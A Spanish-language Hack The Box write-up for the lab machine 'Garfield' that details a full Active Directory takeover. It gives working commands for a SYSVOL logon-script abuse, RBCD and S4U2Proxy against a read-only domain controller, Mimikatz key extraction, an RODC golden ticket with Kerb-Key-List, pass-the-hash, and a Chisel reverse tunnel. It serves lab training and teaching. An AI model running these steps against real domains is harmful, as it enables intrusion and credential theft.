---
Estado: Completada
Plataforma: HackTheBox
SO: Windows Server 2019 (Active Directory)
Dificultad: Hard
VectorInicial: Credenciales proporcionadas y abuso de scriptPath mediante SYSVOL escribible
ServicioInicial: SMB, LDAP y WinRM
PuertoInicial: 445
Usuarios: j.arbuckle, l.wilson, l.wilson_adm, Administrator
Privesc: ForceChangePassword, AddSelf, RBCD sobre RODC, Kerb-Key-List
Tecnicas:
  - GoMap
  - LDAP
  - SYSVOL
  - scriptPath
  - logon script
  - ForceChangePassword
  - RODC
  - RBCD
  - S4U2Proxy
  - Chisel
  - VSS
  - Mimikatz
  - RODC Golden Ticket
  - Kerb-Key-List
  - Pass-the-Hash
Herramientas: gomap 2.4.8, NetExec 1.5.1, Impacket 0.13.1, ldapsearch, smbclient, Chisel 1.13.0, Mimikatz 2.2.0, Rubeus 2.3.3
Fecha: 2026-11-07
---
<img width="300" alt="Garfield" src="img/garfield.png" />

# Garfield — Hack The Box

| Dato | Valor |
| --- | --- |
| Sistema | Windows Server 2019 build 17763 |
| Dificultad | Hard |
| IP asignada | `10.129.244.207` |
| Dominio | `garfield.htb` |
| DC | `DC01.garfield.htb` |
| RODC interno | `RODC01.garfield.htb` (`192.168.100.2`) |
| Credencial inicial | `j.arbuckle / Th1sD4mnC4t!@1978` |

## Flags

| Flag | Ruta | Valor |
| --- | --- | --- |
| Usuario | `C:\Users\l.wilson_adm\Desktop\user.txt` | `[flag omitida]` |
| Root | `C:\Users\Administrator\Desktop\root.txt` | `[flag omitida]` |

## Resumen de la ruta

```text
j.arbuckle
  → escritura de printerDetect.bat en SYSVOL
  → escritura de scriptPath sobre l.wilson
  → el bot ejecuta el logon script como l.wilson
  → ForceChangePassword sobre l.wilson_adm
  → WinRM y user.txt
  → AddSelf a RODC Administrators
  → cuenta de equipo controlada + RBCD sobre RODC01
  → S4U2Proxy como Administrator contra CIFS/RODC01
  → SYSTEM en RODC01 mediante psexec
  → clave AES256 de krbtgt_8245
  → modificación de la Password Replication Policy del RODC
  → RODC Golden Ticket
  → Kerb-Key-List devuelve el NT hash de Administrator
  → Pass-the-Hash por WinRM y root.txt
```

## Enumeración

### GoMap

Se registró primero la versión de GoMap:

```bash
gomap -v
```

```text
gomap: 2.4.8
commit: c48be8a7c23caaff78a8ae0563fb4dcf101b5afb
```

El primer intento excedió el timeout local de 120 segundos. Al repetirlo con un margen mayor terminó en 4 minutos y 23 segundos:

```bash
gomap -s -p - 10.129.244.207
```

Puertos relevantes:

```text
53, 88, 135, 139, 389, 445, 464, 593, 636,
2179, 3268, 3269, 3389, 5985, 9389 y RPC dinámico
```

La combinación de DNS, Kerberos, LDAP, SMB, Global Catalog y ADWS identifica un controlador de dominio. LDAP RootDSE confirmó:

```bash
ldapsearch -x -H ldap://10.129.244.207 -s base -b '' \
  defaultNamingContext rootDomainNamingContext dnsHostName currentTime
```

```text
defaultNamingContext: DC=garfield,DC=htb
dnsHostName: DC01.garfield.htb
```

El DC estaba ocho horas adelantado. En vez de modificar globalmente el reloj de Kali, las operaciones Kerberos se ejecutaron con un offset limitado al proceso mediante `libfaketime`.

### Superficie anónima

NetExec mostraba `Null Auth: True`, pero la sesión nula no podía enumerar shares, usuarios, RIDs ni objetos LDAP. La supuesta detección de PetitPotam de `coerce_plus` era un falso positivo: el módulo podía enlazar la interfaz RPC, pero las llamadas devolvían error y una captura confirmó que no se producía callback SMB.

La máquina proporciona estas credenciales de inicio:

```text
j.arbuckle / Th1sD4mnC4t!@1978
```

### Usuarios, grupos y RODC

```bash
rpcclient -U 'garfield.htb/j.arbuckle%Th1sD4mnC4t!@1978' \
  10.129.244.207 -c 'enumdomusers; enumdomgroups'
```

Usuarios relevantes:

```text
j.arbuckle
l.wilson
l.wilson_adm
krbtgt_8245
```

El sufijo de `krbtgt_8245` indica la presencia de un Read-Only Domain Controller. LDAP confirmó `RODC01$` y mostró un dato crítico: `msDS-RevealedUsers` contenía a `Administrator`, por lo que sus credenciales habían estado cacheadas en el RODC.

```bash
ldapsearch -x -LLL -H ldap://10.129.244.207 \
  -D 'j.arbuckle@garfield.htb' -w 'Th1sD4mnC4t!@1978' \
  -b 'DC=garfield,DC=htb' '(objectClass=computer)' \
  sAMAccountName msDS-RevealedUsers msDS-NeverRevealGroup \
  msDS-RevealOnDemandGroup
```

## Acceso como `l.wilson_adm`

### SYSVOL escribible y `scriptPath`

El directorio `garfield.htb\scripts` de SYSVOL contenía `printerDetect.bat` y era escribible por `j.arbuckle`:

```bash
smbclient //10.129.244.207/SYSVOL \
  -U 'garfield.htb/j.arbuckle%Th1sD4mnC4t!@1978'

smb: \> cd garfield.htb\scripts
smb: \garfield.htb\scripts\> ls
```

`j.arbuckle` también podía modificar `scriptPath` sobre `l.wilson`. El usuario `l.wilson`, a su vez, tenía `User-Force-Change-Password` sobre `l.wilson_adm`.

Para demostrar la cadena sin depender de una reverse shell, el BAT ejecutó como `l.wilson` una acción mínima: restablecer la contraseña de `l.wilson_adm`. Debe elegirse una contraseña temporal propia:

```bat
@echo off
powershell.exe -NoProfile -NonInteractive -ExecutionPolicy Bypass -Command "$s=ConvertTo-SecureString '<CONTRASENA_TEMPORAL>' -AsPlainText -Force; Set-ADAccountPassword -Identity 'l.wilson_adm' -NewPassword $s -Reset"
```

Se subió como `printerDetect.bat` y se asignó a `l.wilson`:

```bash
smbclient //10.129.244.207/SYSVOL \
  -U 'garfield.htb/j.arbuckle%Th1sD4mnC4t!@1978' \
  -c 'cd garfield.htb\scripts; put printerDetect.bat printerDetect.bat'

ldapmodify -x -H ldap://10.129.244.207 \
  -D 'j.arbuckle@garfield.htb' -w 'Th1sD4mnC4t!@1978' <<'LDIF'
dn: CN=Liz Wilson,CN=Users,DC=garfield,DC=htb
changetype: modify
replace: scriptPath
scriptPath: printerDetect.bat
LDIF
```

El bot realizó el logon y ejecutó el script. La nueva credencial permitió entrar por WinRM:

```bash
nxc winrm 10.129.244.207 -u l.wilson_adm \
  -p '<CONTRASENA_TEMPORAL>' \
  -X 'whoami; Get-Content C:\Users\l.wilson_adm\Desktop\user.txt'
```

```text
garfield\l.wilson_adm
[flag omitida]
```

## Acceso SYSTEM a `RODC01`

### AddSelf y cuenta de equipo

`l.wilson_adm` era miembro de `Tier 1`, grupo con `AddSelf` sobre `RODC Administrators`. La membresía se añadió directamente mediante LDAP:

```ldif
dn: CN=RODC Administrators,CN=Users,DC=garfield,DC=htb
changetype: modify
add: member
member: CN=Liz Wilson ADM,CN=Users,DC=garfield,DC=htb
```

El dominio conservaba `ms-DS-MachineAccountQuota: 10`. Se creó una cuenta de equipo controlada y se configuró RBCD sobre `RODC01$`:

```bash
impacket-addcomputer \
  'garfield.htb/l.wilson_adm:<CONTRASENA_TEMPORAL>' \
  -dc-ip 10.129.244.207 \
  -computer-name 'OCGARF$' \
  -computer-pass '<CONTRASENA_EQUIPO>'

impacket-rbcd \
  'garfield.htb/l.wilson_adm:<CONTRASENA_TEMPORAL>' \
  -dc-ip 10.129.244.207 \
  -delegate-to 'RODC01$' \
  -delegate-from 'OCGARF$' \
  -action write
```

### Ticket S4U2Proxy con AES

El RODC rechazaba tickets RC4, por lo que se derivó la clave AES256 de la cuenta de equipo usando este salt:

```text
GARFIELD.HTBhostocgarf.garfield.htb
```

```python
from impacket.krb5.crypto import string_to_key, Enctype

key = string_to_key(
    Enctype.AES256,
    "<CONTRASENA_EQUIPO>",
    "GARFIELD.HTBhostocgarf.garfield.htb",
)
print(key.contents.hex())
```

Para corregir el desfase sin tocar el reloj global se compiló `libfaketime` y se aplicó `FAKETIME='+8h'` únicamente a Impacket:

```bash
LD_PRELOAD=/ruta/libfaketime-time64.so.1 FAKETIME='+8h' \
impacket-getST 'garfield.htb/OCGARF$' \
  -spn 'cifs/RODC01.garfield.htb' \
  -impersonate Administrator \
  -dc-ip 10.129.244.207 \
  -aesKey <AES256_OCGARF>
```

### Pivote hacia la red interna

`DC01` tenía una segunda interfaz `192.168.100.1/24`; `RODC01` resolvía a `192.168.100.2`. Se creó un SOCKS inverso con Chisel:

```bash
# Kali
chisel server --reverse --port 8889

# DC01, dentro de una sesión WinRM que permanezca abierta
C:\Windows\Temp\chisel.exe client <TUN0>:8889 R:socks
```

Un proceso hijo iniciado con `Start-Process` era destruido al cerrar WinRM. La solución fue mantener Chisel en primer plano dentro de una sesión Evil-WinRM abierta. El SOCKS quedó disponible en `127.0.0.1:1080`.

Con el ticket CIFS y el offset temporal, `psexec` creó un servicio como SYSTEM en el RODC:

```bash
export KRB5CCNAME='Administrator@cifs_RODC01.garfield.htb@GARFIELD.HTB.ccache'

LD_PRELOAD=/ruta/libfaketime-time64.so.1 FAKETIME='+8h' \
proxychains4 impacket-psexec -k -no-pass \
  Administrator@RODC01.garfield.htb
```

## De RODC a `Administrator` del dominio

### Clave de `krbtgt_8245`

Una extracción VSS de `NTDS.dit` confirmó el hash NT de `krbtgt_8245`, pero no mostró su clave AES. Además, el hash de `Administrator` aparecía sustituido por el valor vacío, como corresponde a una base RODC que no entrega directamente el secreto.

Desde SYSTEM en `RODC01`, Mimikatz recuperó la clave AES256 de la cuenta `krbtgt_8245`:

```text
privilege::debug
lsadump::lsa /inject /name:krbtgt_8245
```

```text
Kerberos-Newer-Keys
  aes256_hmac: <AES256_KRBTGT_8245>
```

### Password Replication Policy

Aunque `Administrator` figuraba en `msDS-RevealedUsers`, pertenecía a `Administrators`, grupo presente en `msDS-NeverRevealGroup`. `l.wilson_adm` podía modificar las restricciones de cuenta de `RODC01`, por lo que se añadió `Administrator` a la lista permitida y se eliminó la lista que lo bloqueaba:

```ldif
dn: CN=RODC01,OU=Domain Controllers,DC=garfield,DC=htb
changetype: modify
add: msDS-RevealOnDemandGroup
msDS-RevealOnDemandGroup: CN=Administrator,CN=Users,DC=garfield,DC=htb
-
delete: msDS-NeverRevealGroup
```

### RODC Golden Ticket y Kerb-Key-List

Se compiló Rubeus `2.3.3` desde su código fuente. Las versiones anteriores no incluyen `/rodcNumber` y `/keyList`.

Primero se generó un TGT de RODC para `Administrator`:

```powershell
Rubeus-233.exe golden `
  /rodcNumber:8245 `
  /aes256:<AES256_KRBTGT_8245> `
  /user:Administrator `
  /id:500 `
  /domain:garfield.htb `
  /sid:S-1-5-21-2502726253-3859040611-225969357 `
  /outfile:C:\Windows\Temp\rodc-admin.kirbi `
  /nowrap
```

Después se solicitó la lista de claves al DC principal:

```powershell
Rubeus-233.exe asktgs `
  /keyList `
  /service:krbtgt/garfield.htb `
  /dc:DC01.garfield.htb `
  /ticket:C:\Windows\Temp\rodc-admin.kirbi `
  /nowrap
```

```text
TGS request successful
Password Hash: <NT_HASH_ADMINISTRATOR>
```

El hash obtenido permitió Pass-the-Hash por WinRM:

```bash
nxc winrm 10.129.244.207 -u Administrator \
  -H '<NT_HASH_ADMINISTRATOR>' \
  -X 'whoami; Get-Content C:\Users\Administrator\Desktop\root.txt'
```

```text
garfield\administrator
[flag omitida]
```

## Problemas encontrados

- **Timeout inicial de GoMap:** el escaneo completo requería más de 120 segundos; al ampliar el límite terminó correctamente.
- **`Null Auth: True` no implicaba enumeración anónima:** SAMR, shares y búsquedas LDAP devolvían acceso denegado.
- **Falso positivo de coerción:** `coerce_plus` marcaba PetitPotam al enlazar la interfaz, pero las llamadas fallaban y no existía callback.
- **Desfase de ocho horas:** se corrigió por proceso con `libfaketime`, sin cambiar el reloj de Kali.
- **Chisel moría al cerrar WinRM:** debía mantenerse en primer plano dentro de una sesión viva.
- **El ticket RC4 no era suficiente para el RODC:** S4U2Proxy debía solicitarse con la clave AES256 de la cuenta de equipo.
- **`secretsdump -use-keylist` falló al resolver el KDC:** Rubeus 2.3.3 ejecutado desde `DC01` completó la petición correctamente.

## Lecciones

- `krbtgt_<número>` debe hacer pensar inmediatamente en un RODC y en su Password Replication Policy.
- `msDS-RevealedUsers` permite saber qué credenciales han sido cacheadas en el RODC, pero `msDS-NeverRevealGroup` todavía puede bloquear Kerb-Key-List.
- Una escritura aparentemente limitada sobre `scriptPath` se convierte en ejecución de código si el usuario inicia sesión y SYSVOL también es escribible.
- `ForceChangePassword` debe ejercerse mediante la API de AD adecuada; no equivale a conocer la contraseña anterior.
- RBCD contra un RODC puede requerir AES incluso cuando la misma cadena con RC4 funcionaría contra otros equipos.
- Corregir clock skew por proceso evita afectar al resto de sesiones y herramientas del sistema atacante.

## Referencias

- [GhostPack Rubeus](https://github.com/GhostPack/Rubeus)
- [Impacket](https://github.com/fortra/impacket)
- [Chisel](https://github.com/jpillora/chisel)
- [libfaketime](https://github.com/wolfcw/libfaketime)
